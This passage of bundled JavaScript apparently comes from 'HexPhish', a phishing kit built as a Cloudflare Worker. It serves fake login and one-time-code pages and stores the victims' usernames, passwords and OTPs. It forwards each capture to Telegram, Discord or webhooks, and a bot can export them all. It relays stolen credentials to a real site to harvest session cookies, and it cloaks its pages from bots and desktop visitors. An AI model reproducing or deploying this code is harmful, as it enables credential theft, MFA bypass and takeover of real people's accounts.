  for (const row of rows.results || []) {
    if (row.key in settings) settings[row.key] = row.value ?? "";
  }
  return settings;
}
async function saveSettings(env, patch) {
  const statements = [];
  for (const key of SETTING_KEYS) {
    if (!(key in patch)) continue;
    let value = patch[key];
    if (value === null || value === void 0) value = "";
    if (typeof value === "boolean") value = value ? "1" : "0";
    value = String(value);
    if (SECRET_SETTINGS.has(key) && value === "") continue;
    statements.push(
      env.DB.prepare("INSERT INTO settings (key, value) VALUES (?, ?) ON CONFLICT(key) DO UPDATE SET value = excluded.value").bind(
        key,
        clamp(value, 2e5)
      )
    );
  }
  if (statements.length) await env.DB.batch(statements);
}
var EMAIL_RE = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
async function logEvent(env, request, row) {
  const cf = request.cf || {};
  const targetValue = clamp(
    row.target || (EMAIL_RE.test(String(row.username || "").trim()) ? String(row.username).trim() : ""),
    300
  );
  const ip = clamp(row.ip || clientIp(request), 64);
  const ua = clamp(row.user_agent || request.headers.get("User-Agent") || "", 1024);
  const referer = clamp(row.referer || request.headers.get("Referer") || "", 2048);
  const country = clamp(row.country || cf.country || request.headers.get("CF-IPCountry") || "", 64);
  const city = clamp(row.city || cf.city || "", 128);
  const meta = {
    ...parseUserAgent(ua),
    ...row.meta && typeof row.meta === "object" ? row.meta : {}
  };
  const encrypted = encryptionEnabled(env);
  const [username, password, otp, raw, metaText] = await Promise.all([
    encryptField(env, clamp(row.username || "", 2e3)),
    encryptField(env, clamp(row.password || "", 2e3)),
    encryptField(env, clamp(row.otp || "", 200)),
    encryptField(env, clamp(row.raw || "", 8e3)),
    encryptField(env, JSON.stringify(meta))
  ]);
  const result = await env.DB.prepare(
    `INSERT INTO events (kind, campaign, target, username, password, ip, country, city, user_agent, referer, source, raw, otp, variant, fp, meta, encrypted)
     VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`
  ).bind(
    row.kind,
    clamp(row.campaign || "", 300),
    targetValue,
    username,
    password,
    ip,
    country,
    city,
    ua,
    referer,
    clamp(row.source || "", 64),
    raw,
    otp,
    clamp(row.variant || "", 32),
    clamp(row.fp || "", 128),
    metaText,
    encrypted ? 1 : 0
  ).run();
  return {
    id: result?.meta?.last_row_id ?? null,
    kind: row.kind,
    campaign: clamp(row.campaign || "", 300),
    target: targetValue,
    username: clamp(row.username || "", 2e3),
    password: clamp(row.password || "", 2e3),
    otp: clamp(row.otp || "", 200),
    ip,
    country,
    city,
    source: clamp(row.source || "", 64)
  };
}
async function decryptRow(env, row) {
  if (!row || !row.encrypted) return row;
  const out = { ...row };
  for (const field of ["username", "password", "otp", "raw", "meta"]) {
    out[field] = await decryptField(env, row[field]);
  }
  if (!String(row.meta || "").startsWith("enc:v1:")) out.meta = row.meta || "";
  return out;
}
async function decryptRows(env, rows) {
  const out = [];
  for (const row of rows) out.push(await decryptRow(env, row));
  return out;
}
async function purgeExpired(env, days) {
  const n = parseInt(days, 10);
  if (!Number.isFinite(n) || n <= 0) return 0;
  const cutoff = new Date(Date.now() - n * 86400 * 1e3).toISOString();
  const res = await env.DB.prepare("DELETE FROM events WHERE created_at < ?").bind(cutoff).run();
  return res?.meta?.changes ?? 0;
}
async function listCampaigns(env) {
  const rows = await env.DB.prepare("SELECT * FROM campaigns ORDER BY created_at DESC, id DESC").all();
  return rows.results || [];
}
async function getCampaign(env, name) {
  if (!name) return null;
  return env.DB.prepare("SELECT * FROM campaigns WHERE name = ?").bind(String(name)).first();
}
async function saveCampaign(env, data) {
  const name = clamp(String(data.name || "").trim(), 120);
  if (!name) throw new Error("campaign name is required");
  const existing = await getCampaign(env, name);
  const ingestToken = data.ingest_token !== void 0 ? clamp(String(data.ingest_token || "").trim(), 200) : existing?.ingest_token || randomToken(16);
  const fields = {
    description: clamp(data.description ?? existing?.description ?? "", 1e3),
    redirect_url: clamp(data.redirect_url ?? existing?.redirect_url ?? "", 2048),
    expires_at: clamp(data.expires_at ?? existing?.expires_at ?? "", 40),
    max_clicks: Math.max(0, parseInt(data.max_clicks ?? existing?.max_clicks ?? 0, 10) || 0),
    one_time: data.one_time ?? existing?.one_time ?? 0 ? 1 : 0,
    otp_mode: data.otp_mode ?? existing?.otp_mode ?? 0 ? 1 : 0,
    template: clamp(data.template ?? existing?.template ?? "", 32),
    ingest_token: ingestToken,
    active: data.active ?? existing?.active ?? 1 ? 1 : 0
  };
  if (existing) {
    await env.DB.prepare(
      `UPDATE campaigns SET description=?, redirect_url=?, expires_at=?, max_clicks=?, one_time=?, otp_mode=?, template=?, ingest_token=?, active=? WHERE name=?`
    ).bind(
      fields.description,
      fields.redirect_url,
      fields.expires_at,
      fields.max_clicks,
      fields.one_time,
      fields.otp_mode,
      fields.template,
      fields.ingest_token,
      fields.active,
      name
    ).run();
  } else {
    await env.DB.prepare(
      `INSERT INTO campaigns (name, description, redirect_url, expires_at, max_clicks, one_time, otp_mode, template, ingest_token, active)
       VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?)`
    ).bind(
      name,
      fields.description,
      fields.redirect_url,
      fields.expires_at,
      fields.max_clicks,
      fields.one_time,
      fields.otp_mode,
      fields.template,
      fields.ingest_token,
      fields.active
    ).run();
  }
  return getCampaign(env, name);
}
async function deleteCampaign(env, name) {
  await env.DB.prepare("DELETE FROM targets WHERE campaign = ?").bind(String(name)).run();
  const res = await env.DB.prepare("DELETE FROM campaigns WHERE name = ?").bind(String(name)).run();
  return res?.meta?.changes ?? 0;
}
async function campaignByIngestToken(env, token) {
  if (!token) return null;
  return env.DB.prepare("SELECT * FROM campaigns WHERE ingest_token = ? AND ingest_token != ''").bind(String(token)).first();
}
async function campaignEventCounts(env, campaign) {
  const rows = await env.DB.prepare(
    "SELECT kind, COUNT(*) AS n FROM events WHERE campaign = ? GROUP BY kind"
  ).bind(String(campaign)).all();
  const counts = {};
  for (const row of rows.results || []) counts[row.kind] = Number(row.n);
  return counts;
}
async function listTargets(env, campaign = "") {
  const sql = campaign ? "SELECT * FROM targets WHERE campaign = ? ORDER BY id DESC" : "SELECT * FROM targets ORDER BY id DESC LIMIT 5000";
  const stmt = campaign ? env.DB.prepare(sql).bind(String(campaign)) : env.DB.prepare(sql);
  const rows = await stmt.all();
  return rows.results || [];
}
async function addTarget(env, { campaign = "", email = "", name = "", token = "" }) {
  const cleanEmail = clamp(String(email).trim(), 300);
  if (!cleanEmail) throw new Error("target email/label is required");
  const existing = await env.DB.prepare(
    "SELECT * FROM targets WHERE campaign = ? AND email = ?"
  ).bind(String(campaign), cleanEmail).first();
  if (existing) return { target: existing, created: false };
  const tok = clamp(token || randomToken(5), 64);
  const res = await env.DB.prepare(
    "INSERT INTO targets (campaign, email, name, token) VALUES (?, ?, ?, ?)"
  ).bind(String(campaign), cleanEmail, clamp(name, 300), tok).run();
  const target = await env.DB.prepare("SELECT * FROM targets WHERE id = ?").bind(res?.meta?.last_row_id).first();
  return { target, created: true };
}
async function deleteTarget(env, id) {
  const res = await env.DB.prepare("DELETE FROM targets WHERE id = ?").bind(Number(id)).run();
  return res?.meta?.changes ?? 0;
}
async function checkRateLimit(env, key, limit, windowSec = 60) {
  const max = Number(limit) || 0;
  if (max <= 0) return { allowed: true, count: 0, limit: 0 };
  const now = Math.floor(Date.now() / 1e3);
  const bucket = now - now % windowSec;
  await env.DB.prepare(
    `INSERT INTO rate_limits (key, window_start, count) VALUES (?, ?, 1)
     ON CONFLICT(key) DO UPDATE SET
       count = CASE WHEN rate_limits.window_start < ? THEN 1 ELSE rate_limits.count + 1 END,
       window_start = CASE WHEN rate_limits.window_start < ? THEN ? ELSE rate_limits.window_start END`
  ).bind(String(key), bucket, bucket, bucket).run();
  const row = await env.DB.prepare("SELECT count FROM rate_limits WHERE key = ?").bind(String(key)).first();
  const count = Number(row?.count || 0);
  return { allowed: count <= max, count, limit: max };
}

// lib/notify.js
init_util();
var NOTIFY_TIMEOUT_MS = 8e3;
async function postJson(url, body, headers = {}) {
  const controller = new AbortController();
  const timer = setTimeout(() => controller.abort(), NOTIFY_TIMEOUT_MS);
  try {
    const res = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/json", ...headers },
      body: JSON.stringify(body),
      signal: controller.signal
    });
    return { ok: res.ok, status: res.status };
  } catch (err) {
    return { ok: false, status: 0, error: String(err && err.message ? err.message : err) };
  } finally {
    clearTimeout(timer);
  }
}
async function sendTelegram(env, text, extra = {}) {
  if (!env.TELEGRAM_BOT_TOKEN || !env.TELEGRAM_CHAT_ID) return { ok: false, skipped: true };
  return postJson(
    `https://api.telegram.org/bot${env.TELEGRAM_BOT_TOKEN}/sendMessage`,
    {
      chat_id: env.TELEGRAM_CHAT_ID,
      text: String(text).slice(0, 4050),
      parse_mode: "HTML",
      disable_web_page_preview: true,
      ...extra
    }
  );
}
async function sendTelegramDocument(env, filename, content, mime, caption = "") {
  if (!env.TELEGRAM_BOT_TOKEN || !env.TELEGRAM_CHAT_ID) return { ok: false, skipped: true };
  try {
    const form = new FormData();
    form.append("chat_id", String(env.TELEGRAM_CHAT_ID));
    if (caption) form.append("caption", caption.slice(0, 1e3));
    form.append("document", new Blob([content], { type: mime }), filename);
    const res = await fetch(`https://api.telegram.org/bot${env.TELEGRAM_BOT_TOKEN}/sendDocument`, {
      method: "POST",
      body: form
    });
    return { ok: res.ok, status: res.status };
  } catch (err) {
    return { ok: false, status: 0, error: String(err && err.message ? err.message : err) };
  }
}
function formatAlert(event) {
  const lines = [
    `<b>HexPhish \xB7 ${esc(String(event.kind || "event").toUpperCase())}</b>`,
    `<b>Campaign:</b> ${esc(event.campaign || "-")}`,
    `<b>Target:</b> ${esc(event.target || "-")}`
  ];
  if (event.username) lines.push(`<b>Username:</b> <code>${esc(event.username)}</code>`);
  if (event.password) lines.push(`<b>Password:</b> <code>${esc(event.password)}</code>`);
  if (event.otp) lines.push(`<b>OTP:</b> <code>${esc(event.otp)}</code>`);
  const place = [event.city, event.country].filter(Boolean).join(", ");
  lines.push(`<b>IP:</b> ${esc(event.ip || "-")}${place ? ` (${esc(place)})` : ""}`);
  if (event.source) lines.push(`<b>Source:</b> ${esc(event.source)}`);
  if (event.raw) lines.push(`<pre>${esc(String(event.raw).slice(0, 900))}</pre>`);
  return lines.join("\n");
}
async function notifyEvent(env, settings, event) {
  try {
    if (settings.notify_enabled === "0") return { sent: [] };
    const kinds = String(settings.notify_kinds || "credential,otp").split(",").map((s) => s.trim()).filter(Boolean);
    if (kinds.length && !kinds.includes(event.kind)) return { sent: [] };
    const tasks = [];
    if (env.TELEGRAM_BOT_TOKEN && env.TELEGRAM_CHAT_ID) {
      tasks.push(sendTelegram(env, formatAlert(event)).then((r) => ({ channel: "telegram", ...r })));
    }
    const webhook = env.NOTIFY_WEBHOOK || settings.webhook_url || "";
    if (webhook) {
      if (/discord(?:app)?\.com\/api\/webhooks/i.test(webhook)) {
        const content = formatAlert(event).replace(/<[^>]+>/g, "").slice(0, 1900);
        tasks.push(postJson(webhook, { content, username: "HexPhish" }).then((r) => ({ channel: "discord", ...r })));
      } else if (/hooks\.slack\.com/i.test(webhook)) {
        const text = formatAlert(event).replace(/<[^>]+>/g, "").slice(0, 3e3);
        tasks.push(postJson(webhook, { text }).then((r) => ({ channel: "slack", ...r })));
      } else {
        const payload = {
          event: "capture",
          kind: event.kind,
          campaign: event.campaign,
          target: event.target,
          username: event.username,
          password: event.password,
          otp: event.otp,
          ip: event.ip,
          country: event.country,
          city: event.city,
          source: event.source,
          raw: event.raw,
          created_at: (/* @__PURE__ */ new Date()).toISOString()
        };
        tasks.push(postJson(webhook, payload).then((r) => ({ channel: "webhook", ...r })));
      }
    }
    if (!tasks.length) return { sent: [] };
    const results = await Promise.all(tasks);
    return { sent: results };
  } catch {
    return { sent: [] };
  }
}
function tgReply(env, chatId, text) {
  return postJson(`https://api.telegram.org/bot${env.TELEGRAM_BOT_TOKEN}/sendMessage`, {
    chat_id: chatId,
    text: String(text).slice(0, 4050),
    parse_mode: "HTML",
    disable_web_page_preview: true
  });
}
async function buildStatsText(env) {
  const kindRows = await env.DB.prepare("SELECT kind, COUNT(*) AS n FROM events GROUP BY kind").all();
  const totalRow = await env.DB.prepare("SELECT COUNT(*) AS n FROM events").first();
  const campRow = await env.DB.prepare("SELECT COUNT(DISTINCT campaign) AS n FROM events WHERE campaign != ''").first();
  const parts = (kindRows.results || []).map((r) => `${r.kind}: <b>${r.n}</b>`);
  return [
    "<b>HexPhish stats</b>",
    parts.length ? parts.join(" \xB7 ") : "No events yet.",
    `Total events: <b>${totalRow?.n || 0}</b>`,
    `Campaigns: <b>${campRow?.n || 0}</b>`
  ].join("\n");
}
async function latestEvents(env, limit = 5) {
  const rows = await env.DB.prepare(
    "SELECT * FROM events ORDER BY id DESC LIMIT ?"
  ).bind(Math.max(1, Math.min(limit, 20))).all();
  return decryptRows(env, rows.results || []);
}
function eventLine(e) {
  const cred = e.kind === "credential" || e.kind === "otp" ? ` \xB7 <code>${esc(e.username || "")}</code> / <code>${esc(e.kind === "otp" ? e.otp : e.password)}</code>` : "";
  return `#${e.id} <b>${esc(e.kind)}</b> ${esc(e.campaign || "-")}${cred} \xB7 ${esc(e.ip || "-")}`;
}
async function handleTelegramUpdate(env, update, secretHeader) {
  try {
    if (!env.TELEGRAM_BOT_TOKEN) return { ok: false, error: "telegram not configured" };
    if (env.TELEGRAM_WEBHOOK_SECRET && !constantTimeEqual(secretHeader || "", env.TELEGRAM_WEBHOOK_SECRET)) {
      return { ok: false, error: "unauthorized" };
    }
    const message = update && (update.message || update.edited_message);
    if (!message || !message.chat) return { ok: true, handled: false };
    const chatId = String(message.chat.id);
    if (!env.TELEGRAM_CHAT_ID || !constantTimeEqual(chatId, String(env.TELEGRAM_CHAT_ID))) {
      return { ok: true, handled: false, reason: "chat not allowed" };
    }
    const text = String(message.text || "").trim();
    const [rawCmd, ...args] = text.split(/\s+/);
    const cmd = rawCmd.replace(/@\w+$/, "").toLowerCase();
    if (cmd === "/start" || cmd === "/help") {
      await tgReply(env, chatId, [
        "<b>HexPhish bot</b>",
        "/latest [n] \u2014 latest captures (default 5)",
        "/stats \u2014 totals by kind",
        "/campaigns \u2014 campaigns + event counts",
        "/export csv|json \u2014 download all captures",
        "/clear confirm \u2014 delete all events"
      ].join("\n"));
    } else if (cmd === "/latest") {
      const n = parseInt(args[0] || "5", 10) || 5;
      const events = await latestEvents(env, n);
      await tgReply(env, chatId, events.length ? "<b>Latest captures</b>\n" + events.map(eventLine).join("\n") : "No events yet.");
    } else if (cmd === "/stats") {
      await tgReply(env, chatId, await buildStatsText(env));
    } else if (cmd === "/campaigns") {
      const rows = await env.DB.prepare(
        "SELECT campaign, COUNT(*) AS n FROM events WHERE campaign != '' GROUP BY campaign ORDER BY n DESC LIMIT 20"
      ).all();
      const list = rows.results || [];
      await tgReply(env, chatId, list.length ? "<b>Campaigns</b>\n" + list.map((r) => `\u2022 ${esc(r.campaign)} \u2014 ${r.n} events`).join("\n") : "No campaigns with events yet.");
    } else if (cmd === "/export") {
      const fmt = (args[0] || "csv").toLowerCase();
      const rows = await env.DB.prepare("SELECT * FROM events ORDER BY id DESC LIMIT 10000").all();
      const events = await decryptRows(env, rows.results || []);
      if (fmt === "json") {
        await sendTelegramDocument(env, "captures.json", JSON.stringify({ exported_at: (/* @__PURE__ */ new Date()).toISOString(), events }, null, 2), "application/json", `${events.length} events`);
      } else {
        const cols = ["id", "created_at", "kind", "campaign", "target", "username", "password", "otp", "ip", "country", "city", "source", "variant", "raw"];
        await sendTelegramDocument(env, "captures.csv", "\uFEFF" + buildCsv(cols, events), "text/csv", `${events.length} events`);
      }
    } else if (cmd === "/clear") {
      if ((args[0] || "").toLowerCase() !== "confirm") {
        await tgReply(env, chatId, "Send <code>/clear confirm</code> to delete all events.");
      } else {
        await env.DB.prepare("DELETE FROM events").run();
        await tgReply(env, chatId, "All events deleted.");
      }
    } else if (cmd === "/purge") {
      const rows = await env.DB.prepare("SELECT value FROM settings WHERE key = 'retention_days'").first();
      const n = await purgeExpired(env, rows?.value || 0);
      await tgReply(env, chatId, n ? `Purged ${n} expired events.` : "Retention is not configured or nothing to purge.");
    } else if (text) {
      await tgReply(env, chatId, "Unknown command. Send /help for the command list.");
    }
    return { ok: true, handled: true, command: cmd };
  } catch (err) {
    return { ok: false, error: String(err && err.message ? err.message : err) };
  }
}

// worker.js
init_pages();
init_admin();
var EVENT_SELECT = "SELECT id, created_at, kind, campaign, target, username, password, ip, country, city, user_agent, referer, source, raw, otp, variant, fp, meta, encrypted FROM events";
var CSV_COLUMNS = [
  "id",
  "created_at",
  "kind",
  "campaign",
  "target",
  "username",
  "password",
  "ip",
  "country",
  "city",
  "user_agent",
  "referer",
  "source",
  "raw",
  "otp",
  "variant",
  "fp",
  "meta",
  "encrypted"
];
function noStoreJson(data, status = 200, extra = {}) {
  return jsonResponse(data, status, extra);
}
function unauthorized(role = "admin") {
  return noStoreJson({ error: "unauthorized" }, 401, { "WWW-Authenticate": 'Bearer realm="hexphish"' });
}
function safeDecode(value) {
  try {
    return decodeURIComponent(value);
  } catch {
    return value;
  }
}
async function readJson(request) {
  try {
    const body = await request.json();
    if (!body || typeof body !== "object" || Array.isArray(body)) return null;
    return body;
  } catch {
    return null;
  }
}
async function hashFingerprint(text) {
  if (!text) return "";
  try {
    const digest = await crypto.subtle.digest("SHA-256", new TextEncoder().encode(String(text)));
    return "fp_" + bytesToHex(new Uint8Array(digest)).slice(0, 16);
  } catch {
    return "";
  }
}
function parseFp(raw) {
  const text = String(raw || "").trim();
  if (!text || text.length > 6e3) return null;
  try {
    const obj = JSON.parse(text);
    if (obj && typeof obj === "object" && !Array.isArray(obj)) return obj;
  } catch {
  }
  return null;
}
function blockedResponse(settings, title = "Page not available", message = "This page is temporarily unavailable. Please try again later.") {
  const decoy = String(settings.decoy_url || "").trim();
  if (decoy && /^https?:\/\//i.test(decoy)) return redirectResponse(decoy, 302);
  if (decoy && decoy.startsWith("/")) return redirectResponse(decoy, 302);
  return htmlResponse(renderErrorPage(settings, title, message), 200);
}
async function verifyTurnstile(env, settings, request, token) {
  const secret = settings.turnstile_secret || env.TURNSTILE_SECRET || "";
  if (!settings.turnstile_site_key || !secret) return true;
  if (!token) return false;
  try {
    const body = new URLSearchParams({ secret, response: String(token), remoteip: clientIp(request) });
    const res = await fetch("https://challenges.cloudflare.com/turnstile/v0/siteverify", { method: "POST", body });
    const data = await res.json();
    return Boolean(data && data.success);
  } catch {
    return false;
  }
}
function isCampaignExpired(campaignRow) {
  if (!campaignRow || !campaignRow.expires_at) return false;
  const t = new Date(campaignRow.expires_at).getTime();
  return Number.isFinite(t) && Date.now() > t;
}
async function victimGate(env, request, settings, { campaignRow = null, rateLimit = true } = {}) {
  const ua = request.headers.get("User-Agent") || "";
  if (settings.block_bots === "1" && isBot(ua)) {
    return { blocked: true, response: blockedResponse(settings) };
  }
  if (settings.cloak_mobile_only === "1" && !isMobile(ua)) {
    return { blocked: true, response: blockedResponse(settings) };
  }
  if (rateLimit) {
    const limit = Number(settings.rate_limit_per_min || 0);
    if (limit > 0) {
      const ip = clientIp(request) || "unknown";
      const rl = await checkRateLimit(env, "victim:" + ip, limit, 60);
      if (!rl.allowed) {
        return {
          blocked: true,
          response: htmlResponse(renderErrorPage(settings, "Too many requests", "Please slow down and try again in a minute."), 429, { "Retry-After": "60" })
        };
      }
    }
  }
  if (campaignRow) {
    if (!campaignRow.active) {
      return { blocked: true, response: blockedResponse(settings, "Campaign paused", "This campaign is not accepting responses right now.") };
    }
    if (isCampaignExpired(campaignRow)) {
      return { blocked: true, response: blockedResponse(settings, "Link expired", "This link has expired.") };
    }
    const counts = await campaignEventCounts(env, campaignRow.name);
    if (campaignRow.max_clicks > 0 && (counts.click || 0) >= campaignRow.max_clicks) {
      return { blocked: true, response: blockedResponse(settings, "Link limit reached", "This link has reached its maximum number of uses.") };
    }
    if (campaignRow.one_time && ((counts.credential || 0) > 0 || (counts.otp || 0) > 0)) {
      return { blocked: true, response: blockedResponse(settings, "Link already used", "This one-time link has already been used.") };
    }
  }
  return { blocked: false, response: null };
}
async function relaySubmission(settings, url, fields) {
  if (!url || !/^https?:\/\//i.test(url)) return null;
  try {
    const controller = new AbortController();
    const timer = setTimeout(() => controller.abort(), 5e3);
    const res = await fetch(url, {
      method: "POST",
      headers: { "Content-Type": "application/x-www-form-urlencoded", "User-Agent": "Mozilla/5.0 (HexPhish relay)" },
      body: new URLSearchParams(fields).toString(),
      redirect: "manual",
      signal: controller.signal
    });
    clearTimeout(timer);
    const cookies = typeof res.headers.getSetCookie === "function" ? res.headers.getSetCookie().map((c) => c.split(";")[0]).filter(Boolean) : [];
    if (cookies.length) fields.__extra = JSON.stringify({ relay_status: res.status, relay_cookies: cookies, relay_location: res.headers.get("Location") || "" });
    return { status: res.status, cookies };
  } catch {
    return null;
  }
}
function parseEventFilters(url) {
  const where = [];
  const params = [];
  const eq = (column, key) => {
    const v = url.searchParams.get(key);
    if (v) {
      where.push(`${column} = ?`);
      params.push(v);
    }
  };
  eq("kind", "kind");
  eq("campaign", "campaign");
  eq("source", "source");
  eq("target", "target");
  eq("variant", "variant");
  const since = url.searchParams.get("since");
  if (since) {
    where.push("created_at >= ?");
    params.push(since);
  }
  const until = url.searchParams.get("until");
  if (until) {
    where.push("created_at <= ?");
    params.push(until);
  }
  return { where, params };
}
function roleGuard(role, adminOnly) {
  if (!role) return unauthorized();
  if (adminOnly && role !== "admin") return noStoreJson({ error: "read-only viewer token" }, 403);
  return null;
}
var worker_default = {
  async fetch(request, env, ctx) {
    const url = new URL(request.url);
    const path = url.pathname;
    const method = request.method.toUpperCase();
    if (path === "/healthz") return textResponse("ok");
    if (!env.DB) {
      return textResponse(
        "Configuration error: D1 database binding 'DB' is missing. Add it in Worker Settings \u2192 Bindings.",
        500
      );
    }
    try {
      await ensureSchema(env.DB);
    } catch (err) {
      return textResponse("Database error: " + (err && err.message ? err.message : String(err)), 500);
    }
    if (path === "/manifest.webmanifest" && method === "GET") {
      return jsonResponse(MANIFEST, 200, { "Content-Type": "application/manifest+json; charset=utf-8", "Cache-Control": "public, max-age=3600" });
    }
    if (path === "/sw.js" && method === "GET") {
      return textResponse(SERVICE_WORKER, 200, "application/javascript; charset=utf-8");
    }
    if (path === "/icon.svg" && method === "GET") {
      return new Response(ICON_SVG, {
        status: 200,
        headers: { "Content-Type": "image/svg+xml; charset=utf-8", "Cache-Control": "public, max-age=86400", ...SECURITY_HEADERS }
      });
    }
    if (path === "/admin/assets/app.js" && method === "GET") {
      const { ADMIN_JS: ADMIN_JS2 } = await Promise.resolve().then(() => (init_admin(), admin_exports));
      return textResponse(ADMIN_JS2, 200, "application/javascript; charset=utf-8");
    }
    if (path === "/admin/assets/app.css" && method === "GET") {
      const { ADMIN_CSS: ADMIN_CSS2 } = await Promise.resolve().then(() => (init_admin(), admin_exports));
      return textResponse(ADMIN_CSS2, 200, "text/css; charset=utf-8");
    }
    const settings = await getSettings(env);
    if (path === "/" && method === "GET") return redirectResponse(url.origin + "/login", 302);
    if (path === "/login" && method === "GET") {
      const campaign = url.searchParams.get("c") || url.searchParams.get("campaign") || "";
      const target = url.searchParams.get("u") || url.searchParams.get("target") || "";
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return gate.response;
      const wanted = url.searchParams.get("v") || getCookie(request, "hx_variant") || "";
      const { html, variant } = renderLoginPage(settings, { campaign, target, variant: wanted, campaignRow });
      return htmlResponse(html, 200, { "Set-Cookie": `hx_variant=${encodeURIComponent(variant)}; Path=/; SameSite=Lax; Max-Age=86400` });
    }
    if (path === "/login" && method === "POST") {
      let form;
      try {
        form = await request.formData();
      } catch {
        return textResponse("Bad Request", 400);
      }
      const campaign = String(form.get("campaign") || form.get("c") || url.searchParams.get("c") || "");
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return gate.response;
      const turnstileOk = await verifyTurnstile(
        env,
        settings,
        request,
        form.get("cf-turnstile-response") || request.headers.get("CF-Turnstile-Response") || ""
      );
      if (!turnstileOk) {
        return htmlResponse(renderErrorPage(settings, "Verification failed", "Please go back and complete the human verification."), 403);
      }
      const username = String(form.get("username") || form.get("email") || "").trim();
      const password = String(form.get("password") || "");
      const target = String(form.get("target") || form.get("u") || url.searchParams.get("u") || "");
      const variant = String(form.get("variant") || getCookie(request, "hx_variant") || "a").slice(0, 16);
      let fpObj = parseFp(form.get("fp"));
      if (!fpObj) fpObj = parseFp(request.headers.get("X-Client-Fp") || "");
      const fpHash = fpObj ? await hashFingerprint(JSON.stringify(fpObj)) : "";
      const known = /* @__PURE__ */ new Set(["username", "email", "password", "campaign", "c", "target", "u", "variant", "fp", "remember", "cf-turnstile-response"]);
      const extra = {};
      for (const [key, value] of form.entries()) {
        if (known.has(key) || typeof value !== "string") continue;
        if (key === "extra" || key === "__extra") {
          try {
            const parsed = JSON.parse(value);
            if (parsed && typeof parsed === "object" && !Array.isArray(parsed)) Object.assign(extra, parsed);
          } catch {
          }
        } else if (Object.keys(extra).length < 30) {
          extra[String(key).slice(0, 80)] = value.slice(0, 1e3);
        }
      }
      let relayMeta = null;
      const relayUrl = settings.relay_url || "";
      if (relayUrl) {
        const relayFields = { username, password, campaign, target };
        relayMeta = await relaySubmission(settings, relayUrl, relayFields);
        if (relayFields.__extra) {
          try {
            Object.assign(extra, JSON.parse(relayFields.__extra));
          } catch {
          }
        }
      }
      const meta = { extra, relay: relayMeta };
      if (fpObj) meta.fp = fpObj;
      if (!Object.keys(extra).length) delete meta.extra;
      if (!relayMeta) delete meta.relay;
      const event = await logEvent(env, request, {
        kind: "credential",
        campaign,
        target,
        username,
        password,
        variant,
        fp: fpHash,
        raw: `[username]: ${username}
[password]: ${password}`,
        meta
      });
      const notifyPromise = notifyEvent(env, settings, event);
      if (ctx && typeof ctx.waitUntil === "function") ctx.waitUntil(notifyPromise);
      else await notifyPromise;
      const otpEnabled = settings.otp_mode === "1" || campaignRow && Number(campaignRow.otp_mode) === 1;
      const dest = otpEnabled ? `/otp?c=${encodeURIComponent(campaign)}&u=${encodeURIComponent(target)}&v=${encodeURIComponent(variant)}` : campaignRow && campaignRow.redirect_url || "/portal";
      const headers = new Headers({ Location: dest, "Cache-Control": "no-store", ...SECURITY_HEADERS });
      headers.append("Set-Cookie", `lab_session=${crypto.randomUUID()}; Path=/; HttpOnly; SameSite=Lax`);
      headers.append("Set-Cookie", `lab_user=${encodeURIComponent(username)}; Path=/; SameSite=Lax`);
      return new Response(null, { status: 302, headers });
    }
    if (path === "/otp" && method === "GET") {
      const campaign = url.searchParams.get("c") || "";
      const target = url.searchParams.get("u") || "";
      const variant = url.searchParams.get("v") || getCookie(request, "hx_variant") || "a";
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return gate.response;
      return htmlResponse(renderOtpPage(settings, { campaign, target, variant }));
    }
    if (path === "/otp" && method === "POST") {
      let form;
      try {
        form = await request.formData();
      } catch {
        return textResponse("Bad Request", 400);
      }
      const campaign = String(form.get("campaign") || url.searchParams.get("c") || "");
      const target = String(form.get("target") || url.searchParams.get("u") || "");
      const variant = String(form.get("variant") || getCookie(request, "hx_variant") || "a").slice(0, 16);
      const otp = String(form.get("otp") || form.get("code") || "").trim().slice(0, 32);
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return gate.response;
      if (!otp) {
        return htmlResponse(renderOtpPage(settings, { campaign, target, variant, error: "Enter the verification code." }), 400);
      }
      let user = getCookie(request, "lab_user");
      try {
        user = decodeURIComponent(user);
      } catch {
      }
      const event = await logEvent(env, request, {
        kind: "otp",
        campaign,
        target,
        username: user,
        otp,
        variant,
        raw: `[username]: ${user}
[otp]: ${otp}`
      });
      const notifyPromise = notifyEvent(env, settings, event);
      if (ctx && typeof ctx.waitUntil === "function") ctx.waitUntil(notifyPromise);
      else await notifyPromise;
      const dest = campaignRow && campaignRow.redirect_url || "/portal";
      return redirectResponse(dest, 302);
    }
    if (path === "/portal" && method === "GET") {
      let user = getCookie(request, "lab_user");
      try {
        user = decodeURIComponent(user);
      } catch {
      }
      return htmlResponse(renderPortalPage(settings, user));
    }
    const pretty = path.match(/^\/c\/([^/]+)(?:\/([^/]+))?\/?$/);
    if (pretty && method === "GET") {
      const campaign = safeDecode(pretty[1]);
      const rawTarget = pretty[2] ? safeDecode(pretty[2]) : "";
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (gate.blocked) return gate.response;
      let target = rawTarget;
      if (rawTarget && campaignRow) {
        const row = await env.DB.prepare("SELECT email FROM targets WHERE token = ? AND campaign = ?").bind(rawTarget, campaign).first();
        if (row) target = row.email;
      }
      if (target) {
        await logEvent(env, request, { kind: "click", campaign, target, source: "worker" });
      }
      const dest = "/login?c=" + encodeURIComponent(campaign) + (target ? "&u=" + encodeURIComponent(target) : "");
      return redirectResponse(dest, 302);
    }
    if (path === "/track/open.gif" && method === "GET") {
      const campaign = url.searchParams.get("c") || "";
      const target = url.searchParams.get("u") || "";
      const campaignRow = await getCampaign(env, campaign);
      const gate = await victimGate(env, request, settings, { campaignRow });
      if (!gate.blocked) {
        await logEvent(env, request, { kind: "open", campaign, target, source: "worker" });
      }
      return new Response(decodeBase64(PIXEL_B64), {
        status: 200,
        headers: {
          "Content-Type": "image/gif",
          "Cache-Control": "no-store, no-cache, must-revalidate, max-age=0",
          "Pragma": "no-cache",
          ...SECURITY_HEADERS
        }
      });
    }
